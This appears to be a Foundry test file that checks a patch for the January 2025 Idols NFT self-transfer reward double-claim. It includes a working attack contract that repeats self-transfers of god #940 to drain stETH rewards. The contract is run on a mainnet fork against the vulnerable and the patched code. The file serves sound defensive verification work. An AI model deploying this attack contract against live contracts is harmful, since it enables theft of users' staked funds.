// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Idols NFT (Jan 2025) self-transfer reward double-claim.
//
// The fix (patch/fix.diff): IdolMain._beforeTokenTransfer() deletes
// claimedSnapshots[_from] only when _from really gives away its last god
// (balanceOf(_from) == 1 && _from != _to). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-01-IdolsNFT_exp --match-path test/IdolsNFT_patch.sol -vv

interface IIdolMain {
    function safeTransferFrom(address from, address to, uint256 tokenId) external;
    function ownerOf(uint256 tokenId) external view returns (address);
    function balanceOf(address owner) external view returns (uint256);
    function allocatedStethRewards() external view returns (uint256);
    function rewardPerGod() external view returns (uint256);
    function claimedSnapshots(address user) external view returns (uint256);
    function getPendingStethReward(address user) external view returns (uint256);
}

interface IStETH {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

IIdolMain constant IDOLS = IIdolMain(0x439cac149B935AE1D726569800972E1669d17094);
IStETH constant STETH = IStETH(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
address constant ATTACKER = 0xE546480138D50Bb841B204691C39cC514858d101;
uint256 constant TOKEN_ID = 940;

/// The DeFiHackLabs AttackContract from test/IdolsNFT_exp.sol: the whole attack runs in
/// the constructor (2,000 self-transfers of the god it was sent), then everything goes
/// back to the deployer. Approvals and selfdestruct are left out; they do not affect
/// the drain.
contract IdolsSelfTransferAttack {
    constructor() {
        for (uint256 i = 0; i < 2000; i++) {
            uint256 totalRewards = IDOLS.allocatedStethRewards();
            uint256 rewardPerGod = IDOLS.rewardPerGod();
            if (rewardPerGod > totalRewards) {
                break;
            }
            IDOLS.safeTransferFrom(address(this), address(this), TOKEN_ID);
        }
        STETH.transfer(msg.sender, STETH.balanceOf(address(this)));
        IDOLS.safeTransferFrom(address(this), ATTACKER, TOKEN_ID);
    }
}

contract IdolsNFTPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x439cac149b935ae1d726569800972e1669d17094.hex";
    // IdolMain storage slot of rewardPerGod (OZ ERC721Enumerable 0-9, Ownable 10,
    // ReentrancyGuard 11, stethPrincipalBalance 12, allocatedStethRewards 13,
    // marketplaceAddress 14, virtueToken 15, rewardPerGod 16).
    uint256 constant REWARD_PER_GOD_SLOT = 16;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21624139 - 1);
        // anvil_state.json stores the attacker EOA (and 0x5615…b72f, the address the
        // original test deploys its AttackContract to) with code 0x00, a dump artifact.
        // At the fork block the attacker is a plain EOA (no code on Etherscan or in the
        // Playground bundle). With one byte of code, Address.isContract() is true and
        // onlyAllowedContracts reverts, which is why test/IdolsNFT_exp.sol fails offline.
        // Restore the real empty code; the attack contract is deployed with CREATE2
        // below so it does not land on 0x5615…b72f.
        vm.etch(ATTACKER, "");
        vm.label(address(IDOLS), "IdolMain");
        vm.label(address(STETH), "stETH");
    }

    function _applyPatch() internal {
        vm.etch(address(IDOLS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same steps as IdolsNFT_exp.sol: send god #940 to the attack contract's future
    /// address, then deploy it (CREATE2 instead of CREATE, see setUp). Returns the stETH
    /// the attack sent back to this test.
    function _attack() internal returns (uint256 gained) {
        bytes32 salt = keccak256("IdolsNFT_patch");
        address attackAddr =
            vm.computeCreate2Address(salt, keccak256(type(IdolsSelfTransferAttack).creationCode), address(this));
        vm.prank(ATTACKER);
        IDOLS.safeTransferFrom(ATTACKER, attackAddr, TOKEN_ID);
        uint256 before = STETH.balanceOf(address(this));
        IdolsSelfTransferAttack attack = new IdolsSelfTransferAttack{salt: salt}();
        assertEq(address(attack), attackAddr, "deployed where the god was sent");
        gained = STETH.balanceOf(address(this)) - before;
    }

    /// Simulate one reward accrual (what updateRewardPerGod() does to the index) so the
    /// honest flows below have something to claim. allocatedStethRewards already holds
    /// 97.135 stETH, far more than `delta`.
    function _accrue(uint256 delta) internal returns (uint256 rpg) {
        rpg = IDOLS.rewardPerGod() + delta;
        vm.store(address(IDOLS), bytes32(REWARD_PER_GOD_SLOT), bytes32(rpg));
        assertEq(IDOLS.rewardPerGod(), rpg, "slot 16 is rewardPerGod");
    }

    /// Control: the unpatched contract pays rewardPerGod on every self-transfer.
    function test_vulnerable_selfTransferDrainsRewards() public {
        uint256 allocatedBefore = IDOLS.allocatedStethRewards();
        uint256 poolBefore = STETH.balanceOf(address(IDOLS));
        uint256 gained = _attack();
        emit log_named_decimal_uint("vulnerable: attacker stETH gained", gained, 18);
        emit log_named_decimal_uint("vulnerable: allocatedStethRewards before", allocatedBefore, 18);
        emit log_named_decimal_uint("vulnerable: allocatedStethRewards after", IDOLS.allocatedStethRewards(), 18);
        assertGt(gained, 62 ether, "vulnerable IdolMain pays ~62.11 stETH");
        assertEq(allocatedBefore - IDOLS.allocatedStethRewards(), 2000 * IDOLS.rewardPerGod(), "one full index per loop");
        assertLt(STETH.balanceOf(address(IDOLS)), poolBefore - 62 ether, "stETH left the pool");
    }

    /// The patched contract: the same 2,000 self-transfers pay nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 allocatedBefore = IDOLS.allocatedStethRewards();
        uint256 poolBefore = STETH.balanceOf(address(IDOLS));
        uint256 gained = _attack();
        emit log_named_decimal_uint("patched: attacker stETH gained", gained, 18);
        emit log_named_decimal_uint("patched: allocatedStethRewards after", IDOLS.allocatedStethRewards(), 18);
        emit log_named_decimal_uint("patched: IdolMain stETH after", STETH.balanceOf(address(IDOLS)), 18);
        assertEq(gained, 0, "attacker gains no stETH");
        assertEq(IDOLS.allocatedStethRewards(), allocatedBefore, "reward pool untouched");
        assertEq(STETH.balanceOf(address(IDOLS)), poolBefore, "no stETH left IdolMain");
        assertEq(IDOLS.ownerOf(TOKEN_ID), ATTACKER, "god returned, attack ran to completion");
    }

    /// A self-transfer is still allowed and settles real pending rewards exactly once.
    function test_patched_selfTransferPaysPendingOnce() public {
        _applyPatch();
        uint256 delta = 0.01 ether;
        uint256 rpg = _accrue(delta);
        assertEq(IDOLS.getPendingStethReward(ATTACKER), delta, "one god, one accrual pending");

        uint256 allocatedBefore = IDOLS.allocatedStethRewards();
        uint256 balBefore = STETH.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IDOLS.safeTransferFrom(ATTACKER, ATTACKER, TOKEN_ID);
        uint256 paid = STETH.balanceOf(ATTACKER) - balBefore;
        emit log_named_decimal_uint("patched: first self-transfer pays", paid, 18);
        assertApproxEqAbs(paid, delta, 2, "pending paid once (stETH share rounding)");
        assertEq(allocatedBefore - IDOLS.allocatedStethRewards(), delta, "pool reduced by the pending amount");
        assertEq(IDOLS.claimedSnapshots(ATTACKER), rpg, "snapshot current, not deleted");
        assertEq(IDOLS.ownerOf(TOKEN_ID), ATTACKER);

        balBefore = STETH.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IDOLS.safeTransferFrom(ATTACKER, ATTACKER, TOKEN_ID);
        assertEq(STETH.balanceOf(ATTACKER), balBefore, "second self-transfer pays nothing");
    }

    /// Sending the last god to a new holder still pays the sender, clears its snapshot
    /// and starts the receiver at the current index.
    function test_patched_transferLastGodSettlesAndResets() public {
        _applyPatch();
        uint256 delta = 0.01 ether;
        uint256 rpg = _accrue(delta);
        address bob = makeAddr("bob");

        uint256 balBefore = STETH.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IDOLS.safeTransferFrom(ATTACKER, bob, TOKEN_ID);
        assertApproxEqAbs(STETH.balanceOf(ATTACKER) - balBefore, delta, 2, "sender paid its pending reward");
        assertEq(IDOLS.claimedSnapshots(ATTACKER), 0, "sender with 0 gods is cleared, as before");
        assertEq(IDOLS.balanceOf(ATTACKER), 0);
        assertEq(IDOLS.ownerOf(TOKEN_ID), bob);
        assertEq(IDOLS.claimedSnapshots(bob), rpg, "receiver starts at the current index");
        assertEq(IDOLS.getPendingStethReward(bob), 0, "receiver has nothing to claim yet");
    }
}
